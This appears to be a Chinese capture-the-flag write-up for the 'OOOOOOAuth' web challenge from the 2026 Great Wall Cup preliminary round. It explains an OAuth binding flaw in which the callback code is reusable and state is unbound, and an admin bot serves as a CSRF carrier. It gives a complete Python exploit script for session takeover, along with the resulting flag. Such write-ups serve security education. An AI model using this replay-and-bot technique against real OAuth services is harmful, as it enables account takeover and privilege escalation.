---
赛事: 第六届「长城杯」网络安全大赛暨京津冀蒙网络安全技能竞赛（初赛）
年份: 2026
阶段: 初赛
题目: OOOOOOAuth
方向: Web（OAuth 绑定 CSRF + callback 复用提权）
来源:
  - 微信公众号「玄网安全」oPis《第六届"长城杯"网络安全大赛暨京津冀蒙网络安全技能竞赛（初赛）》2026-09-13
  - https://zone.ci/secarticles/wx/574791.html
抓取时间: 2026-12-13
完整度: 完整
---

# OOOOOOAuth

- 方向：Web
- 解出队伍数：1207
- 附件：无（纯环境题）

## 题面

> 无描述。

## 系统结构

FastAPI 实现的 OAuth2 授权码绑定演示站。首页 HTML 注释指向 `/admin/note` 与 `/backup/flag.txt`。`/docs` 暴露全部接口：

- `/register`、`/login`
- `/bind/start`、`/bind/callback`
- `/mock_oauth/authorize`
- `/admin/visit`
- `/flag`

`/admin/visit` 的 OpenAPI 描述写明：**bot 携带固定管理员会话访问本机 `http/https` 地址，不跟随重定向，响应体不回传**——典型 SSRF 打自己人的 XSS/CSRF 载体。`/flag` 需要管理员权限。

## 诱饵

- `/admin/note` 泄漏 `Admin@2026!`；
- 但 `admin` 用户名**禁止注册**，该密码无法登录 → 这是干扰项。
- `/backup/flag.txt` 404。

## 绑定流程与漏洞

1. 已登录用户访问 `/bind/start`，服务签发 JWT `state`，302 到
   `/mock_oauth/authorize?client_id=test&redirect_uri=/bind/callback&state=...`
2. `/mock_oauth/authorize` **不校验登录态**，直接发放 `mock_code_*` 并 302 到 `redirect_uri`；
3. `/bind/callback` 把 OAuth 身份绑到**当前 session 用户**；
4. **若该 OAuth 身份已属于 admin**，任何已登录用户再次访问同一 callback，会返回
   `identity owned by admin, session switched`，当前 session 直接变成 admin。

所以只要让 admin bot 先完成 bind，攻击者再用同一 `code` + `state` 复用 callback 即可提权。`/bind/callback` 没有做 code 的一次性消费，也没有校验 state 与 session 的绑定关系——这是本题的核心漏洞。

## 完整利用脚本

```python
#!/usr/bin/env python3
import base64
import uuid

import requests
import urllib3

urllib3.disable_warnings()

BASE = "https://TARGET"           # 换成当前容器地址
s = requests.Session()
s.verify = False
s.headers["User-Agent"] = "Mozilla/5.0"

# 1) 注册并登录普通用户
user = "atk" + uuid.uuid4().hex[:8]
password = "p@ss1"
s.post(BASE + "/register", data={"username": user, "password": password}, timeout=15)
s.post(BASE + "/login",    data={"username": user, "password": password}, timeout=15)

# 2) 走一遍 /bind/start，拿到 authorize 路径
r = s.get(BASE + "/bind/start", allow_redirects=False, timeout=15)
auth_path = r.headers["location"]

# 3) 从 authorize 拿到 callback 路径（含 code 与 state），但先不自己 bind
r = s.get(BASE + auth_path, allow_redirects=False, timeout=15)
callback_path = r.headers["location"]     # /bind/callback?code=...&state=...

# 4) 让 admin bot 带着管理员会话去访问这个 callback，完成「admin 绑定」
s.get(
    BASE + "/admin/visit",
    params={"url": "http://127.0.0.1:8000" + callback_path},
    timeout=20,
)

# 5) 攻击者复用同一 callback：code 未被消费 + state 未绑定 session => 会话切换
switched = s.get(BASE + callback_path, timeout=15)
print("switch:", switched.text)
print("profile:", s.get(BASE + "/profile", timeout=15).text)

# 6) 读 flag（base64 编码）
flag_resp = s.get(BASE + "/flag", timeout=15)
print("flag api:", flag_resp.text)
blob = flag_resp.json()["flag"]
print(base64.b64decode(blob).decode())
```

## 关键响应

```
switch: {"msg":"identity owned by admin, session switched","user":"admin"}
profile: {"user":"admin","role":"admin"}
flag api: {"flag":"ZmxhZ3swZTJjOTNlYi0xZjg5LTRiMTktOTA3Ny03N2FjMjQzZDJkN2F9"}
flag{0e2c93eb-1f89-4b19-9077-77ac243d2d7a}
```

## Flag

```
flag{0e2c93eb-1f89-4b19-9077-77ac243d2d7a}
```

## 要点回顾

- 入口不是登录框，而是 **`/admin/visit` 这个 bot**——任何「bot 会访问我给的 URL」的功能都要当成 CSRF 通道。
- `/mock_oauth/authorize` 不校验登录态，意味着**任何人**都能拿到一个指向自己 callback 的 code。
- callback 的 code 未一次性消费、state 未绑定当前 session → **同一个 code 可以被第二个会话再用一次**，且这次会把身份强绑到已存在的 admin 上并触发 session switch。

## 参考

- 微信公众号「玄网安全」oPis《第六届"长城杯"网络安全大赛暨京津冀蒙网络安全技能竞赛（初赛）》2026-09-13，镜像 https://zone.ci/secarticles/wx/574791.html
